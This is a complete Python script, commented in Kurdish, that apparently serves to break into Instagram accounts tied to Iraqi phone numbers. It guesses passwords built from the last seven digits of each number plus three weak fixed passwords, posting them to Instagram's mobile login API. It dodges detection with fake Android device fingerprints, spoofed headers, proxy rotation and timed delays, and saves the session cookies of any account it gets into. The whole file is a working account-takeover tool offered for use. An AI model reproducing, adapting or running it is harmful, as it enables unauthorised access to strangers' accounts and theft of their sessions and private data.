#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
checker.py — پشکنینی پاسۆردی ئەکاونتی ئینستاگرام بۆ ژمارە عێراقییەکان
بەبێ هیچ وێنەرەرەوەیەک: ڕاستەوخۆ لەگەڵ API ی مۆبایلی ئینستاگرام.

پاسۆردەکان:
  1) ٧ ژمارەی کۆتایی ژمارەکە   +9647504504567 -> 4504567
  2) 1122334455   3) 1234512345   4) 1234554321

دامەزراندن:
    pip install requests
    pip install curl_cffi      # ئارەزوومەندانە، بەڵام زۆر باشترە

بەکارهێنان:
    python checker.py phones.txt
    python checker.py phones.txt --proxies proxies.txt --delay 45 --jitter 45
    python checker.py phones.txt --dry-run
"""

from __future__ import annotations

import argparse
import csv
import json
import random
import re
import secrets
import sys
import time
import uuid
from datetime import datetime
from pathlib import Path

# --- لایەری HTTP ---
try:
    from curl_cffi import requests as http
    _IMPERSONATE = True
except ImportError:
    import requests as http
    _IMPERSONATE = False

API = "https://i.instagram.com/api/v1"
APP_ID = "567067343352427"
ASBD_ID = "129477"
BLOKS_VERSION = "e2e8c2c0f8a4e3a2f4b9f1f0a8f8f8f8"   # لەگەڵ نوێبوونەوەی ئەپ نوێی بکەرەوە
APP_VERSIONS = ["269.0.0.18.75", "275.0.0.27.98", "282.0.0.19.114"]

STATIC_PASSWORDS = ["1122334455", "1234512345", "1234554321"]

DEVICE_POOL = [
    {"manufacturer": "samsung", "model": "SM-A525F", "device": "a52q", "cpu": "qcom",
     "resolution": "1080x2400", "dpi": "480dpi", "android_version": 30, "android_release": "11.0.0"},
    {"manufacturer": "samsung", "model": "SM-G991B", "device": "o1s", "cpu": "exynos2100",
     "resolution": "1080x2400", "dpi": "480dpi", "android_version": 31, "android_release": "12.0.0"},
    {"manufacturer": "Xiaomi", "model": "M2101K6G", "device": "sweet", "cpu": "qcom",
     "resolution": "1080x2400", "dpi": "440dpi", "android_version": 30, "android_release": "11.0.0"},
    {"manufacturer": "HUAWEI", "model": "MAR-LX1A", "device": "HWMAR", "cpu": "kirin710",
     "resolution": "1080x2340", "dpi": "480dpi", "android_version": 29, "android_release": "10.0.0"},
    {"manufacturer": "OPPO", "model": "CPH2207", "device": "OP4BAF", "cpu": "qcom",
     "resolution": "1080x2400", "dpi": "480dpi", "android_version": 30, "android_release": "11.0.0"},
]


# ------------------------- یارمەتیدەر -------------------------

def normalize_phone(raw: str) -> str | None:
    p = re.sub(r"[^\d+]", "", raw.strip())
    if not p:
        return None
    if p.startswith("00"):
        p = "+" + p[2:]
    elif p.startswith("0"):
        p = "+964" + p[1:]
    elif not p.startswith("+"):
        p = "+" + p
    digits = re.sub(r"\D", "", p)
    if not (digits.startswith("964") and len(digits) == 13):
        return None
    return p


def candidates(phone: str) -> list[str]:
    digits = re.sub(r"\D", "", phone)
    out = [digits[-7:]]
    for pw in STATIC_PASSWORDS:
        if pw not in out:
            out.append(pw)
    return out


def jazoest(value: str) -> str:
    return "2" + str(sum(ord(c) for c in value))


class Identity:
    """فینگەرپرینتی ئامێرێکی ئەندرۆیدی ڕاستەقینە (هەر هەوڵێک جیاواز)."""

    def __init__(self):
        self.device_id = str(uuid.uuid4())
        self.android_id = "android-" + secrets.token_hex(8)
        self.phone_id = str(uuid.uuid4())
        self.adid = str(uuid.uuid4())
        self.uuid = str(uuid.uuid4())
        self.machine_id = secrets.token_hex(12)
        self.waterfall_id = str(uuid.uuid4())
        self.dev = random.choice(DEVICE_POOL)
        self.app_version = random.choice(APP_VERSIONS)

    def user_agent(self) -> str:
        d = self.dev
        return (
            f"Instagram {self.app_version} Android ({d['android_version']}/{d['android_release']}; "
            f"{d['dpi']}; {d['resolution']}; {d['manufacturer']}; {d['model']}; "
            f"{d['device']}; {d['cpu']}; en_US; {random.randint(200000000, 600000000)})"
        )


def new_session(proxy: str | None):
    sess = http.Session(impersonate="chrome") if _IMPERSONATE else http.Session()
    if proxy:
        sess.proxies = {"http": proxy, "https": proxy}
    sess.headers.clear()
    return sess


def bootstrap_csrf(sess, ident: Identity) -> str:
    """کوکی csrftoken دەهێنێت (پێش لۆگین پێویستە)."""
    sess.headers.update({"User-Agent": ident.user_agent()})
    r = sess.get("https://www.instagram.com/", timeout=30)
    token = sess.cookies.get("csrftoken")
    if not token:
        m = re.search(r'"csrf_token":"([^"]+)"', r.text or "")
        token = m.group(1) if m else secrets.token_hex(16)
    return token


def build_headers(ident: Identity, csrf: str, attempt: int) -> dict:
    return {
        "User-Agent": ident.user_agent(),
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "X-IG-App-ID": APP_ID,
        "X-ASBD-ID": ASBD_ID,
        "X-Bloks-Version-Id": BLOKS_VERSION,
        "X-IG-Device-ID": ident.device_id,
        "X-IG-Android-ID": ident.android_id,
        "X-IG-Capabilities": "3brTvwE=",
        "X-IG-Connection-Type": "WIFI",
        "X-IG-Bandwidth-TotalBytes-B": str(random.randint(200000, 900000)),
        "X-IG-Bandwidth-TotalTime-MS": str(random.randint(200, 900)),
        "X-IG-Bandwidth-Speed-KBPS": str(round(random.uniform(800, 6000), 3)),
        "X-IG-WWW-Claim": "0",
        "X-CSRFToken": csrf,
        "X-Pigeon-Session-Id": str(uuid.uuid4()),
        "X-Pigeon-Rawclienttime": f"{time.time():.3f}",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate",
        "Host": "i.instagram.com",
        "Connection": "keep-alive",
        "X-IG-Connection-Speed": f"{random.randint(1000, 7000)}kbps",
        "X-IG-Request-Elapsed-Time-MS": str(random.randint(50, 400)),
        "X-IG-App-Startup-Country": "IQ",
    }


def build_payload(phone: str, password: str, ident: Identity, csrf: str, attempt: int) -> dict:
    return {
        "username": phone,
        "enc_password": f"#PWD_INSTAGRAM_BASIC:0:{password}",
        "device_id": ident.android_id,
        "guid": ident.uuid,
        "phone_id": ident.phone_id,
        "adid": ident.adid,
        "machine_id": ident.machine_id,
        "waterfall_id": ident.waterfall_id,
        "_uuid": ident.uuid,
        "_csrftoken": csrf,
        "jazoest": jazoest(ident.device_id),
        "login_attempt_count": str(attempt),
        "country_codes": '[{"country_code":"964","source":["default"]}]',
        "google_tokens": "[]",
    }


def classify(resp, data: dict) -> tuple[str, str]:
    err = (data.get("error_type") or "").lower()
    msg = (data.get("message") or "").lower()

    if resp.status_code == 200 and data.get("logged_in_user"):
        return "HIT", data["logged_in_user"].get("username", "")
    if err == "bad_password":
        return "FAIL", ""
    if err == "two_factor_required":
        return "2FA", ""
    if err == "challenge_required" or data.get("challenge") or err == "checkpoint_required":
        url = ""
        ch = data.get("challenge") or {}
        if isinstance(ch, dict):
            url = ch.get("url", "")
        return "CHALLENGE", url
    if err in ("rate_limit_error", "please_wait_a_few_minutes") or "wait a few minutes" in msg:
        return "WAIT", ""
    if resp.status_code == 429:
        return "BLOCKED", ""
    return "ERROR", f"{resp.status_code} {err or msg[:120]}"


def try_password(phone: str, password: str, attempt: int, proxy: str | None, session_dir: Path):
    ident = Identity()
    sess = new_session(proxy)
    try:
        csrf = bootstrap_csrf(sess, ident)
        time.sleep(random.uniform(1.5, 4.0))
        resp = sess.post(
            f"{API}/accounts/login/",
            data=build_payload(phone, password, ident, csrf, attempt),
            headers=build_headers(ident, csrf, attempt),
            timeout=40,
        )
        try:
            data = resp.json()
        except Exception:
            data = {}
        status, extra = classify(resp, data)

        if status == "HIT":
            session_dir.mkdir(exist_ok=True)
            (session_dir / f"{phone.lstrip('+')}.json").write_text(
                json.dumps({"cookies": sess.cookies.get_dict(), "username": extra})
            )
        return status, extra
    except Exception as e:
        return "ERROR", f"{type(e).__name__}: {e}"
    finally:
        sess.close()


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("phones_file")
    ap.add_argument("--proxies")
    ap.add_argument("--delay", type=float, default=45)
    ap.add_argument("--jitter", type=float, default=45)
    ap.add_argument("--account-gap", type=float, default=180)
    ap.add_argument("--max-attempts", type=int, default=4)
    ap.add_argument("--out", default="results.csv")
    ap.add_argument("--session-dir", default="sessions")
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()

    phones = []
    for line in Path(args.phones_file).read_text(encoding="utf-8").splitlines():
        n = normalize_phone(line)
        if n and n not in phones:
            phones.append(n)
    if not phones:
        print("هیچ ژمارەیەکی دروست نەدۆزرایەوە.")
        return 1

    proxies = []
    if args.proxies and Path(args.proxies).exists():
        proxies = [l.strip() for l in Path(args.proxies).read_text().splitlines() if l.strip()]
        random.shuffle(proxies)

    if args.dry_run:
        for ph in phones:
            print(ph, "->", candidates(ph))
        return 0

    out = Path(args.out)
    new_file = not out.exists()
    fh = out.open("a", newline="", encoding="utf-8")
    w = csv.writer(fh)
    if new_file:
        w.writerow(["phone", "password", "status", "extra", "time"])

    session_dir = Path(args.session_dir)
    pidx = 0
    print(f"لایەری HTTP: {'curl_cffi (باش)' if _IMPERSONATE else 'requests'}")

    for i, phone in enumerate(phones, 1):
        print(f"\n[{i}/{len(phones)}] {phone}")
        pws = candidates(phone)[: args.max_attempts]
        done = False

        for j, pw in enumerate(pws, 1):
            proxy = proxies[pidx % len(proxies)] if proxies else None
            pidx += 1

            print(f"  ({j}) {pw} ...", end=" ", flush=True)
            status, extra = try_password(phone, pw, j, proxy, session_dir)
            print(status, extra)
            w.writerow([phone, pw, status, extra, datetime.now().isoformat(timespec="seconds")])
            fh.flush()

            if status == "WAIT":
                print("  ⏳ ١٠ خولەک چاوەڕوانی...")
                time.sleep(600 + random.uniform(0, 120))
                status, extra = try_password(phone, pw, j, proxy, session_dir)
                print("  دووبارە:", status)
                w.writerow([phone, pw, status, extra, datetime.now().isoformat(timespec="seconds")])
                fh.flush()

            if status in ("HIT", "2FA", "CHALLENGE"):
                done = True
                break
            if status == "BLOCKED":
                break

            if j < len(pws):
                s = args.delay + random.uniform(0, args.jitter)
                print(f"  ... {s:.0f} چرکە")
                time.sleep(s)

        if not done and i < len(phones):
            s = args.account_gap + random.uniform(0, 120)
            print(f"  ⏸  {s:.0f} چرکە")
            time.sleep(s)

    fh.close()
    print(f"\nتەواو. ئەنجام لە {out}")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\nوەستێنرا.")
